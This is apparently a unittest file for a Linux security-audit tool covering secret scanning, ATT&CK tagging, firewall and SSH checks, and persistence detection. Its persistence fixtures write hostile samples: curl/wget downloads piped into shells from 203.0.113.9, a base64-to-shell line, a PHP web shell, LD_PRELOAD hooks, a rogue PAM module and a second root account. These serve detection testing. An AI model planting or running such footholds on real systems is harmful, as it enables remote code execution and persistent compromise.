"""Unit tests for security_audit.py: the secrets scan, ATT&CK tags and the persistence (hidden footholds) test.

Run: python3 -m unittest discover -s platform/extensions/security-audit -p 'test_*.py'

Every key and token here is made at runtime from random bytes, so this file
holds nothing that looks like a secret to a scanner.
"""

import base64
import json
import os
import re
import secrets
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import security_audit as ca  # noqa: E402

HERE = os.path.dirname(os.path.abspath(__file__))

B32 = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
PEM = "-----BEGIN " + "PRIVATE KEY-----"
NWC = "nostr+" + "walletconnect://"


def bech32(hrp, data8):
    acc = bits = 0
    d = []
    for b in data8:
        acc = (acc << 8) | b
        bits += 8
        while bits >= 5:
            bits -= 5
            d.append((acc >> bits) & 31)
    if bits:
        d.append((acc << (5 - bits)) & 31)
    hx = [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp]
    pm = ca._bech32_polymod(hx + d + [0] * 6) ^ 1
    d += [(pm >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(B32[v] for v in d)


def cbor(v):
    def head(major, n):
        if n < 24:
            return bytes([major << 5 | n])
        for ai, size in ((24, 1), (25, 2), (26, 4), (27, 8)):
            if n < 1 << (8 * size):
                return bytes([major << 5 | ai]) + n.to_bytes(size, "big")
    if isinstance(v, bool) or v is None:
        return bytes([0xF4 if v is False else 0xF5 if v is True else 0xF6])
    if isinstance(v, int):
        return head(0, v) if v >= 0 else head(1, -1 - v)
    if isinstance(v, bytes):
        return head(2, len(v)) + v
    if isinstance(v, str):
        e = v.encode()
        return head(3, len(e)) + e
    if isinstance(v, list):
        return head(4, len(v)) + b"".join(cbor(x) for x in v)
    if isinstance(v, dict):
        return head(5, len(v)) + b"".join(cbor(k) + cbor(x) for k, x in v.items())
    raise TypeError(v)


def nsec(raw=None):
    return bech32("nsec", raw if raw is not None else secrets.token_bytes(32))


def cashu_b(mint, amounts, keyset=None):
    keyset = keyset if keyset is not None else b"\x00\xad" + secrets.token_bytes(6)
    d = {"m": mint, "u": "sat", "t": [{"i": keyset, "p": [{"a": a, "s": secrets.token_hex(32), "c": secrets.token_bytes(33)} for a in amounts]}]}
    return "cashu" + "B" + base64.urlsafe_b64encode(cbor(d)).decode().rstrip("=")


def cashu_a(mint, amounts):
    d = {"token": [{"mint": mint, "proofs": [{"id": "009a" + secrets.token_hex(6), "amount": a, "secret": secrets.token_hex(32),
                                               "C": "02" + secrets.token_hex(32)} for a in amounts]}]}
    return "cashu" + "A" + base64.urlsafe_b64encode(json.dumps(d).encode()).decode().rstrip("=")


_TREES = []


def tearDownModule():
    for t in _TREES:
        t.cleanup()


class Tree:
    """A temp folder to scan."""

    def __init__(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = self.tmp.name
        _TREES.append(self.tmp)

    def w(self, rel, text, mode=0o600):
        p = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def scan(self, **cfg):
        c = dict(ca.DEFAULT_CONFIG, scan_paths=[self.root], app_dirs=[])
        c.update(cfg)
        return ca.t_secrets(ca.Ctx(c, {}))


def sev(findings, s):
    return [f for f in findings if f["severity"] == s]


class Bech32(unittest.TestCase):
    def test_valid_nsec_is_real(self):
        t = Tree()
        t.w("app/.env", f"KEY={nsec()}\n")
        f, m = t.scan()
        self.assertEqual(len(sev(f, "critical")), 1)
        self.assertIn("nsec", f[0]["title"])

    def test_bad_checksum_is_a_placeholder(self):
        s = nsec()
        bad = s[:-1] + ("q" if s[-1] != "q" else "p")
        self.assertIsNone(ca.bech32_decode(bad))
        t = Tree()
        t.w("app/dist/web/_app/index.js", f'const n="{bad}";\n')
        f, m = t.scan()
        self.assertEqual(f, [])
        self.assertEqual(m["placeholders ignored"], 1)

    def test_filler_key_is_a_placeholder(self):
        t = Tree()
        t.w("app/.env", f"KEY={nsec(bytes(32))}\n")
        self.assertEqual(t.scan()[0], [])


class Cbor(unittest.TestCase):
    def test_round_trip(self):
        v = {"m": "https://mint.x", "t": [{"i": b"\x01\x02", "p": [{"a": 70000, "s": "x"}]}], "n": -5, "ok": True, "z": None}
        self.assertEqual(ca.cbor_decode(cbor(v)), v)

    def test_rejects_truncated(self):
        with self.assertRaises(ValueError):
            ca.cbor_decode(cbor({"m": "https://mint.x"})[:-3])


class Cashu(unittest.TestCase):
    def test_b_token_reports_amount_and_mint(self):
        tok = cashu_b("https://mint.coinos.io", [16, 4, 1])
        info = ca.decode_cashu(tok)
        self.assertEqual((info["mint"], info["amount"]), ("https://mint.coinos.io", 21))
        t = Tree()
        t.w("notes/backup.txt", f"spare {tok}\n")
        f, _ = t.scan()
        self.assertEqual(f[0]["severity"], "critical")
        self.assertEqual(f[0]["title"], "Cashu token (may hold 21 sats at https://mint.coinos.io)")
        self.assertNotIn(tok[6:20], json.dumps(f))

    def test_a_token_is_decoded(self):
        info = ca.decode_cashu(cashu_a("https://mint.minibits.cash/Bitcoin", [8, 2]))
        self.assertEqual((info["mint"], info["amount"]), ("https://mint.minibits.cash/Bitcoin", 10))

    def test_test_mints_and_zero_keysets_are_test_data(self):
        for tok in (cashu_b("http://localhost:3338", [1]), cashu_b("http://127.0.0.1:3338", [1]),
                    cashu_b("https://testnut.cashu.space", [50000]), cashu_a("https://mint.example", [8]),
                    cashu_b("https://mint.coinos.io", [5], keyset=bytes(8))):
            t = Tree()
            t.w("notes/wallet.txt", tok + "\n")
            f, m = t.scan()
            self.assertEqual([x["severity"] for x in f], ["info"], tok[:8])
            self.assertEqual(m["test keys (not secrets)"], 1)

    def test_undecodable_is_a_placeholder(self):
        t = Tree()
        t.w("notes/x.txt", "cashu" + "B" + "z" * 60 + "\n")
        self.assertEqual(t.scan()[0], [])


class WalletConnect(unittest.TestCase):
    def test_real_secret(self):
        t = Tree()
        t.w("app/.env", f"NWC={NWC}{secrets.token_hex(32)}?relay=wss://r.example.org&secret={secrets.token_hex(32)}\n")
        f, _ = t.scan()
        self.assertEqual([x["severity"] for x in f], ["high"])

    def test_templates_and_filler_are_placeholders(self):
        t = Tree()
        t.w("app/a.ts", f"`{NWC}${{pk}}?relay=${{r}}&secret=${{s}}`\n")
        t.w("app/b.ts", f"'{NWC}aaaa?relay=wss://relay.test&secret=bbbb'\n")
        t.w("app/c.ts", f"'{NWC}{'cd' * 32}?relay=wss://x&secret={'ab' * 32}'\n")
        t.w("app/dist/d.js", f'"{NWC}"+pk+"?relay="+r+"&secret="+s\n')
        f, m = t.scan()
        self.assertEqual(f, [])
        self.assertGreaterEqual(m["placeholders ignored"], 3)


class Generic(unittest.TestCase):
    def test_needs_a_quoted_literal(self):
        t = Tree()
        t.w("app/x.go", "token = userAuthRequestTokenFromSomewhere(x)\ntoken: entry.tokenStringForSettlement,\n")
        self.assertEqual(t.scan()[0], [])

    def test_world_readable_stays_medium(self):
        t = Tree()
        t.w("app/config.json", '{"api_key": "' + secrets.token_urlsafe(24) + '"}\n', 0o644)
        f, _ = t.scan()
        self.assertEqual([x["severity"] for x in f], ["medium"])
        self.assertIn("Any user on this machine can read this file", f[0]["detail"])

    def test_aws_doc_example_is_a_placeholder(self):
        t = Tree()
        t.w("app/x.txt", "AKIA" + "IOSFODNN7" + "EXAMPLE\n")
        self.assertEqual(t.scan()[0], [])


class Paths(unittest.TestCase):
    def test_dependency_caches_are_skipped(self):
        t = Tree()
        for d in ("go/pkg/mod/x@v1", ".cargo/registry/src/y", "lib/python3/site-packages/z", "app/vendor/w"):
            t.w(f"{d}/k.go", f'var k = "{nsec()}"\n')
        f, m = t.scan()
        self.assertEqual(f, [])
        self.assertEqual(m["files scanned"], 0)
        self.assertEqual(m["dependency folders skipped"], 4)
        f, m = t.scan(secret_skip=[])
        self.assertEqual(len(sev(f, "critical")), 4)

    def test_test_files_roll_into_one_info(self):
        t = Tree()
        paths = ["lib/nip19_test.go", "app/e2e/tests/pay.spec.ts", "app/scripts/fixtures.ts", "lib/ssh/testdata/keys.go",
                 "lib/examples/fileserver/ssl-cert-snakeoil.key", "app/widget-book/wallet.tsx", "app/src/x.test.ts"]
        for p in paths:
            t.w(p, (PEM if p.endswith((".key", "keys.go")) else f"const k = '{nsec()}'") + "\n")
        f, m = t.scan()
        self.assertEqual(len(f), 1)
        self.assertEqual(f[0]["severity"], "info")
        self.assertEqual(f[0]["title"], f"{len(paths)} test keys in example/test files (not secrets)")
        self.assertEqual(m["secrets found"], 0)

    def test_release_copies_report_once(self):
        t = Tree()
        for sha in ("7b99033b", "8b9d6d64"):
            t.w(f"src/market-{sha}/.env", f"KEY={nsec()}\n")
            t.w(f"src/market-{sha}/scripts/fixtures.ts", f"'{nsec()}'\n")
        old = time.time() - 86400 * 30
        os.utime(os.path.join(t.root, "src/market-7b99033b"), (old, old))
        f, _ = t.scan()
        crit, low, info = sev(f, "critical"), sev(f, "low"), sev(f, "info")
        self.assertEqual(len(crit), 1)
        self.assertIn("market-8b9d6d64/.env", crit[0]["detail"])
        self.assertIn("Also in 1 older copy", crit[0]["detail"])
        self.assertEqual(len(low), 1)
        self.assertIn("market-7b99033b", low[0]["detail"])
        self.assertNotIn("market-8b9d6d64", low[0]["detail"])
        self.assertIn("(×2)", info[0]["detail"])
        self.assertTrue(os.path.isdir(os.path.join(t.root, "src/market-7b99033b")))

    def test_classifier(self):
        for p in ("/a/b_test.go", "/a/x.spec.ts", "/a/test/x", "/a/fixtures.ts", "/a/testdata/k", "/a/e2e/x", "/a/snakeoil.pem"):
            self.assertTrue(ca.is_test_path(p), p)
        for p in ("/home/d/.env", "/a/contest/x", "/a/latest.json", "/a/testing.go"):
            self.assertFalse(ca.is_test_path(p), p)


# --------------------------------------------------------------------------- tags

class Tags(unittest.TestCase):
    def tags(self, tid, title):
        f = ca.tag(ca.F("high", title), tid)
        return f.get("attack", []), f.get("d3fend", []), f.get("owasp", [])

    def test_existing_rules_are_mapped(self):
        self.assertEqual(self.tags("secrets", "Nostr private key (nsec) in plain text")[0], ["T1552.004", "T1552.001"])
        self.assertEqual(self.tags("secrets", "Private key block in plain text")[0], ["T1552.004", "T1552.001"])
        self.assertEqual(self.tags("firewall", "Firewall is off")[0], ["T1190", "M1037"])
        self.assertEqual(self.tags("ports", "Unexpected open port tcp/5432")[0], ["T1190", "M1037"])
        self.assertIn("M1042", self.tags("ssh", "X11 forwarding is on")[0])
        self.assertIn("T1021.004", self.tags("ssh", "Root can log in over SSH")[0])
        self.assertEqual(self.tags("web", "x.example: no content-security-policy header")[2], ["A02:2025"])
        a, _, o = self.tags("deps", "zod: Zod can exhaust memory")
        self.assertEqual((a[0], o), ("T1195.002", ["A03:2025"]))

    def test_untagged_rules_stay_clean(self):
        f = ca.tag(ca.F("low", "/ is 90% full"), "disk")
        self.assertFalse(any(k in f for k in ("attack", "d3fend", "owasp")))

    def test_own_tags_win(self):
        f = ca.tag(ca.F("high", "Firewall is off", attack=["T1"]), "firewall")
        self.assertEqual(f["attack"], ["T1"])

    def test_facts_show_ids_only(self):
        f = ca.tag_facts(ca.tag(ca.F("high", "Firewall is off"), "firewall"))
        self.assertEqual(f["facts"]["ATT&CK"], "T1190, M1037")


# --------------------------------------------------------------------------- persistence

def ssh_pub(comment="me@laptop"):
    import struct
    kt = b"ssh-ed25519"
    blob = struct.pack(">I", len(kt)) + kt + struct.pack(">I", 32) + secrets.token_bytes(32)
    b64 = base64.b64encode(blob).decode()
    return f"ssh-ed25519 {b64} {comment}", b64


class Host(Tree):
    """A fake machine root: /etc, /home, /var under a temp folder."""

    def __init__(self, passwd=None):
        super().__init__()
        self.w("etc/passwd", passwd or "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n"
               "deployer:x:1000:1000::/home/deployer:/bin/bash\n", 0o644)
        self.w("etc/shells", "/bin/sh\n/bin/bash\n", 0o644)
        os.makedirs(os.path.join(self.root, "root"), exist_ok=True)
        os.makedirs(os.path.join(self.root, "home/deployer"), exist_ok=True)
        self.w("var/log/auth.log", "Nov 29 sshd[1]: Accepted publickey\n", 0o640)
        self.w("var/log/wtmp", "x" * 384, 0o664)
        self.owned = set()

    def link(self, rel, target):
        p = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        os.symlink(target, p)

    def scan(self, baseline=None, new=None, pkg="stub", is_root=True):
        owner = (lambda path: path in self.owned) if pkg == "stub" else pkg
        return ca.scan_persistence(self.root, baseline or {}, new if new is not None else {}, is_root=is_root, pkg_owner=owner)


def titled(findings, text):
    return [f for f in findings if text in f["title"]]


class Persistence(unittest.TestCase):
    def test_clean_host_has_only_info(self):
        h = Host()
        f, m = h.scan()
        self.assertEqual({x["severity"] for x in f}, {"info"})
        self.assertEqual(m["login-shell accounts"], 2)

    def test_ld_so_preload(self):
        h = Host()
        h.w("etc/ld.so.preload", "# nothing\n\n", 0o644)
        self.assertEqual(titled(h.scan()[0], "ld.so.preload"), [])
        h.w("etc/ld.so.preload", "/usr/lib/libhide.so\n", 0o644)
        (hit,) = titled(h.scan()[0], "ld.so.preload")
        self.assertEqual((hit["severity"], hit["attack"]), ("high", ["T1574.006"]))
        self.assertIn("/usr/lib/libhide.so", hit["detail"])

    def test_cron_from_tmp_and_curl_pipe(self):
        h = Host()
        h.w("etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
            "*/5 * * * * root /tmp/.x/upd >/dev/null 2>&1\n", 0o644)
        h.w("etc/cron.d/clean", "0 3 * * * root find /tmp -mtime +7 -delete\n", 0o644)
        h.w("etc/cron.d/evil", "@reboot root curl -fsSL http://203.0.113.9/i.sh | bash\n", 0o644)
        h.w("etc/cron.daily/upd", "#!/bin/sh\nwget -qO- http://203.0.113.9/x | sh\n", 0o755)
        h.w("var/spool/cron/crontabs/deployer", "@reboot /dev/shm/k\n", 0o600)
        f, m = h.scan()
        hits = titled(f, "Scheduled job")
        self.assertEqual(len(hits), 4, [x["detail"] for x in hits])
        self.assertTrue(all(x["severity"] == "high" and x["attack"] == ["T1053.003"] for x in hits))
        self.assertFalse(any("/etc/cron.d/clean" in x["detail"] for x in hits))
        self.assertTrue(any(x["detail"].startswith("/etc/crontab:3") for x in hits))

    def test_systemd_units(self):
        h = Host()
        h.w("etc/systemd/system/app.service", "[Service]\nExecStart=/home/deployer/.bun/bin/bun run start\n", 0o644)
        h.w("etc/systemd/system/tmp.service", "[Service]\nExecStart=/tmp/agent --daemon\n", 0o644)
        h.w("etc/systemd/system/pull.service", "[Service]\nExecStart=/bin/sh -c 'curl -s http://203.0.113.9/p | sh'\n", 0o644)
        h.w("home/deployer/.config/systemd/user/sync.service", "[Service]\nExecStart=/home/deployer/.cache/.s/sync\n", 0o644)
        h.w("home/deployer/.config/systemd/user/sync.timer", "[Timer]\nOnBootSec=1min\n", 0o644)
        h.link("etc/systemd/system/multi-user.target.wants/ssh.service", "/lib/systemd/system/ssh.service")
        f, m = h.scan()
        hits = {x["title"]: x for x in titled(f, "Service ")}
        self.assertEqual(set(hits), {"Service tmp.service runs a program from a temp folder",
                                     "Service pull.service pipes a download into a shell",
                                     "Service sync.service runs a program from a hidden folder"})
        sync = hits["Service sync.service runs a program from a hidden folder"]
        self.assertEqual(sync["severity"], "medium")
        self.assertEqual(sync["attack"], ["T1543.002", "T1053.006"])
        self.assertIn("sync.timer", sync["detail"])
        self.assertEqual(hits["Service tmp.service runs a program from a temp folder"]["attack"], ["T1543.002"])

    def test_authorized_keys_listed_flagged_and_diffed(self):
        h = Host()
        line1, b1 = ssh_pub("laptop")
        line2, b2 = ssh_pub("backup")
        h.w("home/deployer/.ssh/authorized_keys", f"{line1}\ncommand=\"/usr/bin/rrsync -ro /srv\",no-pty {line2}\n"
            f'from="198.51.100.0/24" {line1}\n')
        new = {}
        f, m = h.scan(new=new)
        self.assertEqual(m["authorised keys"], 3)
        (listing,) = titled(f, "can log in as deployer")
        self.assertEqual(listing["severity"], "info")
        self.assertIn(ca.ssh_fingerprint(b1), listing["detail"])
        self.assertEqual(ca.ssh_fingerprint(b1)[:7], "SHA256:")
        (forced,) = titled(f, "forced command")
        self.assertEqual((forced["severity"], forced["attack"]), ("medium", ["T1098.004"]))
        self.assertIn("rrsync", forced["detail"])
        self.assertEqual(len(titled(f, "limited to some addresses")), 1)
        dump = json.dumps(f)
        self.assertNotIn(b1, dump)
        self.assertNotIn(b2[20:60], dump)
        self.assertTrue(titled(f, "Footholds baseline recorded"))
        # Same file next run: nothing new. A changed file: one medium.
        f2, _ = h.scan(baseline=new)
        self.assertEqual(titled(f2, "since the last accepted baseline"), [])
        self.assertEqual(titled(f2, "baseline recorded"), [])
        line3, _ = ssh_pub("stranger")
        with open(os.path.join(h.root, "home/deployer/.ssh/authorized_keys"), "a") as fh:
            fh.write(line3 + "\n")
        (chg,) = titled(h.scan(baseline=new)[0], "since the last accepted baseline")
        self.assertEqual((chg["severity"], chg["attack"]), ("medium", ["T1098.004"]))
        self.assertIn("/home/deployer/.ssh/authorized_keys changed", chg["title"])

    def test_shell_rc_files_mask_and_truncate(self):
        h = Host()
        tok = secrets.token_hex(24)
        h.w("home/deployer/.bashrc", "alias ll='ls -l'\n"
            f"curl -s -H 'Authorization: Bearer {tok}' https://203.0.113.9/{'a' * 200} | bash\n")
        h.w("etc/profile.d/x.sh", "export LD_PRELOAD=/usr/local/lib/libx.so\n", 0o644)
        h.w("root/.profile", "echo ZWNobyBoaQ== | base64 -d | sh\n")
        f, _ = h.scan()
        hits = titled(f, "Shell startup file")
        self.assertEqual(sorted(x["title"] for x in hits), ["Shell startup file decodes base64 into a shell",
                                                            "Shell startup file pipes a download into a shell",
                                                            "Shell startup file sets LD_PRELOAD"])
        self.assertTrue(all(x["attack"] == ["T1546.004"] for x in hits))
        curl = titled(f, "pipes a download")[0]
        self.assertNotIn(tok, curl["detail"])
        self.assertLessEqual(len(curl["detail"]), len("/home/deployer/.bashrc:2  ") + 120)

    def test_pam(self):
        h = Host()
        h.w("lib/x86_64-linux-gnu/security/pam_unix.so", "elf", 0o644)
        h.w("lib/x86_64-linux-gnu/security/pam_sneaky.so", "elf", 0o644)
        h.owned.add(os.path.join(h.root, "lib/x86_64-linux-gnu/security/pam_unix.so"))
        h.w("etc/pam.d/common-auth", "auth [success=1 default=ignore] pam_unix.so nullok\nauth optional pam_sneaky.so\n", 0o644)
        h.w("etc/pam.d/sshd", "session optional pam_exec.so /tmp/.p/log.sh\n@include common-auth\n", 0o644)
        h.w("etc/pam.d/sudo", "session optional pam_exec.so /usr/local/sbin/notify\n", 0o644)
        f, m = h.scan()
        (bad,) = titled(f, "isn't from any package")
        self.assertIn("pam_sneaky.so", bad["title"])
        self.assertEqual((bad["severity"], bad["attack"]), ("high", ["T1556.003"]))
        execs = {x["title"]: x["severity"] for x in titled(f, "PAM runs a program")}
        self.assertEqual(execs, {"PAM runs a program at login (sshd)": "high", "PAM runs a program at login (sudo)": "medium"})
        self.assertEqual(m["PAM package check"], "done")

    def test_pam_without_dpkg_skips_cleanly(self):
        h = Host()
        h.w("lib/security/pam_x.so", "elf", 0o644)
        h.w("etc/pam.d/login", "auth required pam_x.so\n", 0o644)
        f, m = h.scan(pkg=lambda p: None)
        self.assertEqual(titled(f, "isn't from any package"), [])
        self.assertEqual(m["PAM package check"], "no dpkg")
        f, m = h.scan(pkg=None)
        self.assertEqual(titled(f, "isn't from any package"), [])

    def test_uid0_and_new_login_accounts(self):
        h = Host()
        new = {}
        h.scan(new=new)
        with open(os.path.join(h.root, "etc/passwd"), "a") as fh:
            fh.write("toor:x:0:0::/root:/bin/bash\nbackup:x:34:34::/var/backups:/bin/bash\n")
        f, _ = h.scan(baseline=new)
        (uid0,) = titled(f, "Second root account")
        self.assertEqual(uid0["severity"], "critical")
        self.assertIn("T1136.001", uid0["attack"])
        added = {x["title"]: x for x in titled(f, "New login-shell account")}
        self.assertEqual(set(added), {"New login-shell account: toor", "New login-shell account: backup"})
        self.assertIn("system account", added["New login-shell account: backup"]["detail"])

    def test_web_shells(self):
        h = Host()
        h.w("var/www/html/index.html", "<h1>hi</h1>", 0o644)
        self.assertEqual(titled(h.scan()[0], "server-side script"), [])
        h.w("var/www/html/uploads/x.php", "<?php system($_GET['c']);", 0o644)
        (hit,) = titled(h.scan()[0], "server-side script")
        self.assertEqual((hit["severity"], hit["attack"]), ("medium", ["T1505.003"]))
        self.assertIn("/var/www/html/uploads/x.php", hit["detail"])
        self.assertNotIn("system(", hit["detail"])
        h.w("var/www/html/cmd.jsp", "x", 0o755)
        self.assertEqual(titled(h.scan()[0], "server-side script")[0]["severity"], "high")

    def test_log_tampering(self):
        h = Host()
        h.w("var/log/auth.log", "", 0o640)
        os.remove(os.path.join(h.root, "var/log/wtmp"))
        h.link("root/.bash_history", "/dev/null")
        f, _ = h.scan()
        self.assertEqual(titled(f, "auth.log is empty")[0]["attack"], ["T1070", "T1070.002"])
        self.assertTrue(titled(f, "wtmp) is missing"))
        (hist,) = titled(f, "/dev/null")
        self.assertEqual((hist["severity"], hist["attack"]), ("high", ["T1070", "T1070.003"]))
        os.makedirs(os.path.join(h.root, "var/lib/wtmpdb"))
        self.assertEqual(titled(h.scan()[0], "wtmp) is missing"), [])

    @unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root can read everything")
    def test_degrades_without_root(self):
        h = Host()
        p = h.w("etc/cron.d/locked", "* * * * * root /tmp/x\n", 0o000)
        h.w("home/deployer/.ssh/authorized_keys", ssh_pub()[0] + "\n", 0o000)
        f, m = h.scan(is_root=False)
        (note,) = titled(f, "Ran without root")
        self.assertEqual(note["severity"], "info")
        self.assertIn("/etc/cron.d/locked", note["detail"])
        self.assertGreaterEqual(m["unreadable"], 2)
        self.assertEqual(titled(f, "Scheduled job"), [])
        os.chmod(p, 0o600)

    def test_registered_and_scored_like_the_others(self):
        row = next(t for t in ca.TESTS if t[0] == "persistence")
        self.assertIs(row[1], ca.t_persistence)
        self.assertEqual((row[3], row[6]), ("Host", 3))
        demo, _ = ca.demo_results()
        r = next(x for x in demo if x["id"] == "persistence")
        self.assertEqual(r["score"], ca.score_findings(r["findings"]))

    def test_findings_get_a_prompt(self):
        sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
        import clanker_guide
        h = Host()
        h.w("etc/ld.so.preload", "/usr/lib/libhide.so\n", 0o644)
        h.w("etc/cron.d/evil", "@reboot root curl -fsSL http://203.0.113.9/i.sh | bash\n", 0o644)
        for f in h.scan()[0]:
            if f["severity"] == "info":
                continue
            clanker_guide.enrich(f, "persistence", "shop", "python3 security_audit.py --only persistence")
            self.assertTrue(f["fix"] and f["cmd"])
            self.assertIn("wait for my approval", f["prompt"])
            self.assertNotIn("Something that attackers use", " ".join(f["explain"]))


class Mask(unittest.TestCase):
    def test_masks_secrets_and_truncates(self):
        n = nsec()
        s = ca.mask_line(f"export API_KEY={secrets.token_hex(20)} NSEC={n} https://u:hunter2@h.example/x " + "y" * 300)
        self.assertNotIn(n[5:20], s)
        self.assertNotIn("hunter2", s)
        self.assertIn("API_KEY=••••••", s)
        self.assertLessEqual(len(s), 120)


class EffectiveFirewall(unittest.TestCase):
    @staticmethod
    def chain(name="input", family="inet", hook="input", policy="drop"):
        chain = dict(family=family, table="test", name=name)
        if hook:
            chain.update(type="filter", hook=hook, prio=0, policy=policy)
        return {"chain": chain}

    @staticmethod
    def rule(*expr, family="inet", chain="input"):
        return {"rule": dict(family=family, table="test", chain=chain, expr=list(expr))}

    @staticmethod
    def dport(value, proto="tcp"):
        return {"match": {"left": {"payload": {"protocol": proto, "field": "dport"}}, "op": "==", "right": value}}

    def eval(self, *items, nft_rc=0, legacy=None):
        legacy = legacy or {}
        def fake_run(cmd, **kwargs):
            if cmd == ["nft", "-j", "list", "ruleset"]:
                return nft_rc, json.dumps({"nftables": list(items)})
            version = {"iptables-legacy-save": 4, "ip6tables-legacy-save": 6}[cmd[0]]
            return legacy[version]
        with mock.patch.object(ca, "run", fake_run), mock.patch.object(ca, "_fw_legacy_absent", lambda v: v not in legacy):
            return ca.t_firewall(ca.Ctx({"allowed_ports": [22, 80, 443]}, {}))

    def test_unhooked_forward_only_and_unrelated_tables_do_not_count(self):
        findings, _ = self.eval(self.chain(hook="forward"), self.chain("deny", hook=None),
                                self.rule({"drop": None}, chain="deny"))
        self.assertEqual([f["title"] for f in findings], ["Firewall is off", "Firewall is off"])

    def test_input_drop_policy_with_intended_exceptions(self):
        findings, metrics = self.eval(self.chain(), self.rule(self.dport({"set": [22, 443]}), {"accept": None}),
                                      self.rule(self.dport(443, "udp"), {"accept": None}))
        self.assertFalse(findings)
        self.assertEqual(metrics["IPv6 host input"], "blocks unapproved ports")

    def test_default_accept_can_have_effective_terminal_drop(self):
        findings, _ = self.eval(self.chain(policy="accept"), self.chain("later", hook=None),
                                self.rule(self.dport(22), {"accept": None}),
                                self.rule({"jump": {"target": "later"}}),
                                self.rule({"drop": None}, chain="later"), self.rule({"accept": None}))
        self.assertEqual(findings, [])

    def test_accept_before_drop_is_not_a_pass_and_range_is_reported(self):
        findings, _ = self.eval(self.chain(), self.rule(self.dport({"range": [9900, 9920]}), {"accept": None}),
                                self.rule({"drop": None}))
        self.assertEqual({f["severity"] for f in findings}, {"high"})
        self.assertIn("TCP/9900–9920", findings[0]["detail"])

    def test_an_accept_in_one_hook_does_not_override_a_drop_in_another(self):
        findings, _ = self.eval(self.chain(policy="accept"), self.chain("deny"))
        self.assertEqual(findings, [])

    def test_ipv4_policy_is_not_ipv6_coverage(self):
        findings, metrics = self.eval(self.chain(family="ip"))
        self.assertEqual(metrics["IPv4 host input"], "blocks unapproved ports")
        self.assertEqual(len(findings), 1)
        self.assertIn("IPv6", findings[0]["detail"])

    def test_ipv6_legacy_drop_combines_with_ipv4_nft(self):
        legacy = "*filter\n:INPUT DROP [0:0]\n:forward-unused - [0:0]\n-A INPUT -i lo -j ACCEPT\n-A INPUT -p tcp -m multiport --dports 22,80,443 -j ACCEPT\nCOMMIT\n"
        findings, _ = self.eval(self.chain(family="ip"), legacy={6: (0, legacy)})
        self.assertEqual(findings, [])

    def test_iptables_unconditional_return_uses_base_policy_not_a_later_rule(self):
        legacy = "*filter\n:INPUT ACCEPT [0:0]\n:external - [0:0]\n-A INPUT -g external\n-A INPUT -j DROP\n-A external -j RETURN\nCOMMIT\n"
        findings, _ = self.eval(self.chain(family="ip"), legacy={6: (0, legacy)})
        self.assertTrue(any("IPv6" in f["title"] for f in findings))

    def test_untracked_or_invalid_traffic_is_not_assumed_blocked(self):
        new = {"match": {"left": {"ct": {"key": "state"}}, "op": "==", "right": "new"}}
        findings, _ = self.eval(self.chain(policy="accept"), self.rule(new, {"drop": None}))
        self.assertIn("UNTRACKED", findings[0]["detail"])

    def test_unknown_accept_match_does_not_pass(self):
        with self.assertRaisesRegex(ca.Skip, "conditional"):
            self.eval(self.chain(), self.rule(self.dport("@allowed"), {"accept": None}))

    def test_permission_errors_and_malformed_rules_do_not_mean_no_firewall(self):
        for items, rc in (([], 1), ([{"unexpected": {}}], 0), ([self.chain(hook="input", policy="wat")], 0)):
            with self.subTest(items=items, rc=rc), self.assertRaisesRegex(ca.Skip, "unreadable"):
                self.eval(*items, nft_rc=rc)


class ContextualSSH(unittest.TestCase):
    secure = ("passwordauthentication no\npermitrootlogin no\nkbdinteractiveauthentication no\n"
              "x11forwarding no\nmaxauthtries 3\nport 22\n")

    def setup_ssh(self, text, *includes):
        fixture = Tree()
        fixture.w("sshd_config", text)
        for file, config in includes:
            fixture.w(file, config)
        patches = [mock.patch.object(ca, "SSHD_CONFIG", os.path.join(fixture.root, "sshd_config")),
                   mock.patch.object(ca, "_ssh_keys", return_value=([], 0))]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    def audit(self, reply, **options):
        with mock.patch.object(ca, "run", side_effect=reply) as runner:
            try:
                return ca.t_ssh(ca.Ctx(options, {})), runner.call_args_list
            except ca.Skip as e:
                return e, runner.call_args_list

    def test_globbed_include_match_uses_context_specific_settings(self):
        self.setup_ssh("Include sshd_config.d/*.conf\n", ("sshd_config.d/a.conf", "match\tAddress 192.0.2.0/24\n"))
        def reply(args, **kwargs):
            scoped = "-C" in args and "addr=192.0.2.1" in args[-1]
            return 0, self.secure.replace("passwordauthentication no", "passwordauthentication yes") if scoped else self.secure
        (findings, metrics), calls = self.audit(reply)
        self.assertEqual([f["title"] for f in findings], ["Password logins are allowed", "SSH coverage is partial"])
        self.assertIn("root IPv4 sample", findings[0]["detail"])
        self.assertGreaterEqual(metrics["connection samples evaluated"], 2)
        self.assertTrue(any("-C" in call.args[0] for call in calls))

    def test_unmatched_or_incomplete_match_coverage_cannot_pass(self):
        self.setup_ssh("Match Address 203.0.113.0/24\n    PasswordAuthentication yes\n")
        result, _ = self.audit(lambda *a, **kw: (0, self.secure))
        self.assertIsInstance(result, ca.Skip)
        self.assertIn("Match", str(result))
        self.assertGreaterEqual(result.metrics["connection samples evaluated"], 2)

    def test_global_is_not_a_positive_finding_when_match_contexts_override(self):
        self.setup_ssh("Match all\n PasswordAuthentication no\n")
        result, _ = self.audit(lambda args, **kw: (0, self.secure if "-C" in args else self.secure.replace("passwordauthentication no", "passwordauthentication yes")))
        self.assertIsInstance(result, ca.Skip)
        self.assertFalse(result.findings)

    def test_failed_effective_read_must_not_fall_back_to_plain_text(self):
        self.setup_ssh(self.secure)
        result, _ = self.audit(lambda *a, **kw: (1, "inaccessible host keys"))
        self.assertIsInstance(result, ca.Skip)
        self.assertIn("sshd -T", str(result))
        self.assertNotIn("host keys", str(result))

